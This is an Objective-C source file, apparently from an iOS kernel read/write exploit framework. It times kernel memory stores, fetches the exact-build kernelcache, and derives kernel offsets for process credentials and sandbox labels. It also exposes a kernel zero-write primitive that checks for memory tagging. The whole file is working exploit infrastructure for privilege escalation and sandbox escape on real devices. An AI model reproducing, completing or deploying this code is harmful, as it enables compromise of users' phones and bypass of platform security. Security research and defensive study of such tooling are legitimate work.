#import "krw_ext.h"
#import "krw_api_internal.h"
#import "kpf.h"
#import "grabkernel.h"
#import "utils.h"

#import <dlfcn.h>
#import <mach-o/getsect.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <errno.h>
#import <mach/machine.h>
#import <string.h>
#import <unistd.h>

@interface KRWContext (ExtBulk)
- (void)releaseObservedLoadResult:(nullable KRWModelLoadResult *)result;
@end

static BOOL gStoresCalibrated, gStoresSynchronous;
static uint64_t gStoreMicroseconds;

void KRWExtSettleAsyncStores(unsigned milliseconds) {
    unsigned wait = milliseconds;
    if (gStoresCalibrated) {
        if (gStoresSynchronous) {
            wait = 0;
        } else {
            uint64_t measured = gStoreMicroseconds * 3 / 1000 + 20;
            if (measured < wait) wait = (unsigned)measured;
        }
    }
    if (wait) usleep(wait * 1000);
}

int64_t KRWExtUnloadDelayNS(int64_t fallback) {
    if (!gStoresCalibrated) return fallback;
    if (gStoresSynchronous) return 0;
    int64_t measured = (int64_t)(gStoreMicroseconds * 3 + 20000) * 1000;
    return measured < fallback ? measured : fallback;
}

static uint64_t ExtElapsedMicroseconds(uint64_t start) {
    static mach_timebase_info_data_t timebase;
    if (!timebase.denom) mach_timebase_info(&timebase);
    return (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000);
}

// The acknowledgement cache record has just been frozen, so
// host_statistics64 copies its buffer verbatim and a UINT64_MAX unsigned-max
// store into that buffer is observable from user space with no further kernel
// write. The kernel rebuilds the buffer once the record is rearmed at session
// end, so the probe lanes need no restore.
void KRWExtCalibrateStores(KRWContext *context, int flavor, unsigned count,
                           uint64_t dataAddress, NSData *frozen) {
    if (gStoresCalibrated ||
        [NSProcessInfo.processInfo.arguments
            containsObject:@"--no-store-calibration"]) return;
    const size_t window = (size_t)count * sizeof(uint32_t);
    if ((dataAddress & 7) != 0 || window < 24 || frozen.length != window ||
        count > KRW_HOST_VM_INFO64_COUNT) return;
    const unsigned trials = 3;
    uint64_t worstMicroseconds = 0;
    unsigned worstPolls = 0, completed = 0;
    for (unsigned trial = 0; trial < trials; ++trial) {
        const size_t offset = window - 8 * (trial + 1);
        uint64_t before = 0;
        memcpy(&before, (const uint8_t *)frozen.bytes + offset, 8);
        if (before == UINT64_MAX) continue;
        KRWModelLoadResult *loadResult = nil;
        NSError *storeError = nil;
        if (![context write64MaxAtAddress:dataAddress + offset
                                    value:UINT64_MAX
                               loadResult:&loadResult
                                    error:&storeError]) return;
        const uint64_t start = mach_absolute_time();
        unsigned polls = 0;
        BOOL visible = NO;
        uint32_t words[KRW_HOST_VM_INFO64_COUNT];
        while (!visible) {
            mach_msg_type_number_t got = count;
            ++polls;
            memset(words, 0, sizeof words);
            if (host_statistics64(mach_host_self(), flavor,
                                  (host_info64_t)words, &got) == KERN_SUCCESS &&
                got == count) {
                uint64_t value = 0;
                memcpy(&value, (const uint8_t *)words + offset, 8);
                visible = value == UINT64_MAX;
            }
            if (visible || ExtElapsedMicroseconds(start) > 3000000) break;
            usleep(200);
        }
        [context releaseObservedLoadResult:loadResult];
        if (!visible) {
            [context emit:@"KRW store timing inconclusive; keeping fixed waits"];
            return;
        }
        const uint64_t microseconds = polls <= 1 ? 0 :
            ExtElapsedMicroseconds(start);
        if (microseconds > worstMicroseconds) worstMicroseconds = microseconds;
        if (polls > worstPolls) worstPolls = polls;
        ++completed;
    }
    if (completed != trials) return;
    gStoresSynchronous = worstPolls <= 1;
    gStoreMicroseconds = worstMicroseconds;
    gStoresCalibrated = YES;
    [context emit:[NSString stringWithFormat:
        @"KRW store timing: worst %llu us over %u stores (%@)",
        worstMicroseconds, trials,
        gStoresSynchronous ? @"visible on return" : @"asynchronous"]];
}

static NSString *gExtError = @"";

NSString *krw_ext_last_error(void) { return gExtError; }

// "read_template" -> section __HWX,__read of the image this code lives in.
NSData *KRWExtEmbeddedTemplate(NSString *name) {
    Dl_info info;
    if (!dladdr((const void *)&KRWExtEmbeddedTemplate, &info) ||
        !info.dli_fbase) {
        return nil;
    }
    NSString *section = [@"__" stringByAppendingString:
        [name stringByReplacingOccurrencesOfString:@"_template"
                                        withString:@""]];
    unsigned long size = 0;
    const uint8_t *bytes = getsectiondata(
        (const struct mach_header_64 *)info.dli_fbase, "__HWX",
        section.UTF8String, &size);
    return bytes && size ? [NSData dataWithBytes:bytes length:size] : nil;
}

// 24A94232 (iPhone Duo, 27.1) has no firmware listed anywhere; its kernel is
// the one in 24A94425. 24A427 is the 27.0 build preinstalled on the iPhone 19
// line; only 24A437 was published for those devices. The KASLR step still
// refuses a kernelcache whose version string is not the running kernel's.
NSString *KRWExtKernelBuild(NSString *build) {
    if ([build isEqualToString:@"24A94232"]) build = @"24A94425";
    if ([build isEqualToString:@"24A427"]) build = @"24A437";
    // An earlier engine version kept the same image under a lower-case
    // machine name: use it instead of downloading it again.
    char machineText[64] = {0};
    size_t machineSize = sizeof machineText - 1;
    if (build.length &&
        sysctlbyname("hw.machine", machineText, &machineSize, NULL, 0) == 0) {
        NSString *machine = @(machineText);
        NSURL *directory = [[NSFileManager.defaultManager
            URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask].firstObject
            URLByAppendingPathComponent:@"Kernelcaches"];
        NSURL *now = [directory URLByAppendingPathComponent:[NSString
            stringWithFormat:@"kernelcache.%@-%@.im4p", machine, build]];
        NSURL *before = [directory URLByAppendingPathComponent:[NSString
            stringWithFormat:@"kernelcache.%@-%@.im4p",
                machine.lowercaseString, build]];
        NSFileManager *files = NSFileManager.defaultManager;
        if (![now isEqual:before] && ![files fileExistsAtPath:now.path] &&
            [files fileExistsAtPath:before.path]) {
            [files moveItemAtURL:before toURL:now error:nil];
        }
    }
    return build;
}

static NSString *SysctlText(const char *name) {
    char text[128] = {0};
    size_t size = sizeof text - 1;
    if (sysctlbyname(name, text, &size, NULL, 0) != 0) return nil;
    return @(text);
}

// The exact-build kernelcache the engine used: bundled, else its cache file.
static NSString *KernelcachePath(NSString *machine, NSString *build) {
    for (NSString *name in @[
            [NSString stringWithFormat:@"kernelcache.%@-%@", machine, build],
            [NSString stringWithFormat:@"kernelcache.%@-%@",
                machine.lowercaseString, build],
            @"kernelcache"]) {
        NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
        if (path.length) return path;
    }
    NSURL *caches = [NSFileManager.defaultManager
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask].firstObject;
    NSString *path = [[caches URLByAppendingPathComponent:@"Kernelcaches"]
        URLByAppendingPathComponent:[NSString stringWithFormat:
            @"kernelcache.%@-%@.im4p", machine, build]].path;
    return [NSFileManager.defaultManager fileExistsAtPath:path] ? path : nil;
}

static NSString *DownloadKernelcache(NSString *machine, NSString *build) {
    NSString *board = SysctlText("hw.target");
    if (!board.length) {
        gExtError = @"KPF: exact-build kernelcache download needs hw.target";
        return nil;
    }
    NSURL *caches = [NSFileManager.defaultManager
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask].firstObject;
    NSURL *directory = [caches URLByAppendingPathComponent:@"Kernelcaches"
                                               isDirectory:YES];
    NSError *directoryError = nil;
    if (![NSFileManager.defaultManager
            createDirectoryAtURL:directory
     withIntermediateDirectories:YES attributes:nil error:&directoryError]) {
        gExtError = [NSString stringWithFormat:
            @"KPF: cannot create kernelcache directory: %@",
            directoryError.localizedDescription ?: @"unknown error"];
        return nil;
    }
    NSURL *url = [directory URLByAppendingPathComponent:
        [NSString stringWithFormat:@"kernelcache.%@-%@.im4p", machine, build]];
    NSString *os = [machine.lowercaseString hasPrefix:@"ipad"] ?
        @"iPadOS" : @"iOS";
    for (unsigned attempt = 0; attempt < 2; ++attempt) {
        if (attempt) sleep(2);
        [NSFileManager.defaultManager removeItemAtURL:url error:nil];
        if (!grab_kernelcache_for(os, build, machine, board, url.path)) {
            gExtError = [NSString stringWithFormat:
                @"KPF: kernelcache download failed: %@",
                grabkernel_last_error() ?: @"unknown error"];
            continue;
        }
        NSNumber *size = nil;
        [url getResourceValue:&size forKey:NSURLFileSizeKey error:nil];
        if (size.unsignedLongLongValue >= (1ULL << 20)) return url.path;
        [NSFileManager.defaultManager removeItemAtURL:url error:nil];
        gExtError = @"KPF: downloaded kernelcache is truncated";
    }
    return nil;
}

BOOL krw_process_layout(KRWProcessLayout *layout) {
    static KPFResult result;
    static NSString *resultKey;
    if (!layout) return NO;
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        gExtError = @"";
        NSString *machine = SysctlText("hw.machine");
        NSString *build = KRWExtKernelBuild(SysctlText("kern.osversion"));
        NSOperatingSystemVersion osVersion =
            NSProcessInfo.processInfo.operatingSystemVersion;
        // XNU 11215 puts p_ucred at +0x20; KPF can mistake the adjacent
        // syscall_filter_mask pointer at +0x28 for it.
        BOOL usesXNU11215ProcROLayout = osVersion.majorVersion == 18 &&
            osVersion.minorVersion <= 3;
        if (!machine.length || !build.length) {
            gExtError = @"KPF: device model or kernel build is unavailable";
            return NO;
        }
        BOOL clearSword = krw_active_backend() == KRWBackendClearSword;
        NSString *backendKey = clearSword ? @"clearsword" : @"terminus";
        NSString *key = [NSString stringWithFormat:@"%@-%@-%@-%zu", machine,
            build, backendKey, sizeof(KPFResult)];
        if (![key isEqualToString:resultKey]) {
            NSURL *caches = [NSFileManager.defaultManager
                URLsForDirectory:NSCachesDirectory
                       inDomains:NSUserDomainMask].firstObject;
            NSURL *cacheURL = [caches
                URLByAppendingPathComponent:@"krw-process-layout.plist"];
            NSDictionary *cached = [NSDictionary dictionaryWithContentsOfURL:cacheURL];
            NSData *blob = cached[@"result"];
            if ([cached[@"key"] isEqual:key] &&
                [blob isKindOfClass:NSData.class] &&
                blob.length == sizeof(KPFResult)) {
                memcpy(&result, blob.bytes, sizeof result);
            } else {
                NSString *path = KernelcachePath(machine, build);
                if (!path && clearSword) {
                    path = DownloadKernelcache(machine, build);
                }
                if (!path) {
                    if (!gExtError.length) {
                        gExtError = @"KPF: the exact-build kernelcache is not on disk";
                    }
                    return NO;
                }
                char reason[256] = "";
                KPFResult derived;
                memset(&derived, 0, sizeof derived);
                int status = clearSword ?
                    kpf_derive_process_file(path.fileSystemRepresentation,
                        &derived, reason, sizeof reason) :
                    kpf_derive_file(path.fileSystemRepresentation, &derived,
                        reason, sizeof reason);
                if (usesXNU11215ProcROLayout) {
                    derived.procROCredOffset = 0x20;
                }
                BOOL processLayoutFound = derived.procROOffset &&
                    derived.procROCredOffset && derived.credLabelOffset &&
                    derived.labelSandboxOffset;
                BOOL requiredLayoutFound = clearSword ? processLayoutFound :
                    derived.allproc && derived.procPidOffset &&
                    processLayoutFound;
                if (status != 0 && !requiredLayoutFound) {
                    gExtError = [NSString stringWithFormat:
                        @"KPF: derivation failed: %s", reason];
                    return NO;
                }
                result = derived;
                [@{@"key": key,
                   @"result": [NSData dataWithBytes:&result length:sizeof result]}
                    writeToURL:cacheURL atomically:YES];
            }
            resultKey = key;
        }
        if (usesXNU11215ProcROLayout) {
            result.procROCredOffset = 0x20;
        }
        BOOL processLayoutFound = result.procROOffset &&
            result.procROCredOffset && result.credLabelOffset &&
            result.labelSandboxOffset;
        if ((clearSword && !processLayoutFound) ||
            (!clearSword && (!result.allproc || !result.procPidOffset ||
                              !processLayoutFound))) {
            gExtError = @"KPF: process layout not found in this kernel";
            return NO;
        }
        layout->allproc = result.allproc;
        layout->procPidOffset = result.procPidOffset;
        layout->procROOffset = result.procROOffset;
        layout->procROCredOffset = result.procROCredOffset;
        layout->credLabelOffset = result.credLabelOffset;
        layout->labelSandboxOffset = result.labelSandboxOffset;
        gExtError = @"";
        return YES;
    } @finally {
        [lock unlock];
    }
}

BOOL krw_ext_socket_carrier(void) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *context = KRWAPIContext();
        return context.primitiveActive && [context isStableSocketCarrierActive];
    } @finally {
        [lock unlock];
    }
}

BOOL krw_ext_bulk_useful(void) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *context = KRWAPIContext();
        return context.primitiveActive && ![context supportsStableSocketCarrier];
    } @finally {
        [lock unlock];
    }
}

BOOL krw_ext_clean_exact_write(void) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *context = KRWAPIContext();
        if (!context.primitiveActive) return NO;
        if ([context isStableSocketCarrierActive]) return YES;
        return context->_target.transientZeroWrite &&
            context->_target.zeroMapCount == 2;
    } @finally {
        [lock unlock];
    }
}

BOOL krw_memory_tagging_enabled(BOOL *enabled, NSString **message) {
    if (message) *message = nil;
    if (!enabled) {
        if (message) *message = @"memory-tagging result pointer is null";
        return NO;
    }

    int value = 0;
    size_t size = sizeof value;
    if (sysctlbyname("hw.optional.arm.FEAT_MTE", &value, &size, NULL, 0) == 0) {
        if (size != sizeof value) {
            if (message) *message = [NSString stringWithFormat:
                @"unexpected hw.optional.arm.FEAT_MTE value size: %lu", size];
            return NO;
        }
        *enabled = value != 0;
        return YES;
    }

    int error = errno;
    if (error != ENOENT) {
        if (message) *message = [NSString stringWithFormat:
            @"hw.optional.arm.FEAT_MTE query failed: errno %d (%s)",
            error, strerror(error)];
        return NO;
    }

    uint32_t cpuFamily = 0;
    size = sizeof cpuFamily;
    char machine[64] = {0};
    size_t machineSize = sizeof machine - 1;
    if (sysctlbyname("hw.cpufamily", &cpuFamily, &size, NULL, 0) != 0 ||
        size != sizeof cpuFamily ||
        sysctlbyname("hw.machine", machine, &machineSize, NULL, 0) != 0) {
        if (message) *message =
            @"MTE sysctl is absent and device identity could not be verified";
        return NO;
    }

    if (cpuFamily != CPUFAMILY_ARM_FIRESTORM_ICESTORM ||
        strncmp(machine, "iPhone13,", 9) != 0) {
        NSString *machineName =
            [NSString stringWithUTF8String:machine] ?: @"unknown";
        if (message) *message = [NSString stringWithFormat:
            @"MTE sysctl is absent on unverified device %@ (CPU family %#x)",
            machineName, cpuFamily];
        return NO;
    }

    *enabled = NO;
    if (message) *message =
        @"MTE sysctl is absent; verified A14 iPhone has no MTE, using buffer writes";
    return YES;
}

int krw_kzero64(uint64_t address) {
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        if (krw_active_backend() == KRWBackendClearSword) {
            if (!krw_is_ready()) {
                return KRWAPISetError(KRWStatusNotReady,
                    @"kzero64 before krw_init");
            }
            if ((address & 7) != 0) {
                return KRWAPISetError(KRWStatusInvalidArgument,
                    @"kzero64 requires an aligned 8-byte address");
            }
            BOOL tagging = NO;
            NSString *mteMessage = nil;
            if (!krw_memory_tagging_enabled(&tagging, &mteMessage)) {
                return KRWAPISetError(KRWStatusPrimitiveFailed,
                    mteMessage ?: @"could not determine memory-tagging support");
            }
            if (mteMessage) KRWAPILog(mteMessage);
            if (tagging) {
                return KRWAPISetError(KRWStatusPrimitiveFailed,
                    @"ClearSword has no MTE-safe zero-write carrier");
            }
            const uint64_t zero = 0;
            return krw_kwritebuf(address, &zero, sizeof zero);
        }

        KRWContext *context = KRWAPIContext();
        if (!context.primitiveActive) {
            return KRWAPISetError(KRWStatusNotReady, @"kzero64 before krw_init");
        }
        if ((address & 7) != 0) {
            return KRWAPISetError(KRWStatusInvalidArgument,
                @"kzero64 requires an aligned 8-byte address");
        }
        if ([context isStableSocketCarrierActive] ||
            !context->_target.transientZeroWrite) {
            const uint64_t zero = 0;
            return krw_kwritebuf(address, &zero, sizeof zero);
        }
        NSError *error = nil;
        if (![context zero64AtAddress:address error:&error]) {
            return KRWAPISetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:@"kzero64 %@ failed: %@",
                    KRWHex64(address),
                    error.localizedDescription ?: context.lastError]);
        }
        KRWAPIClearError();
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}
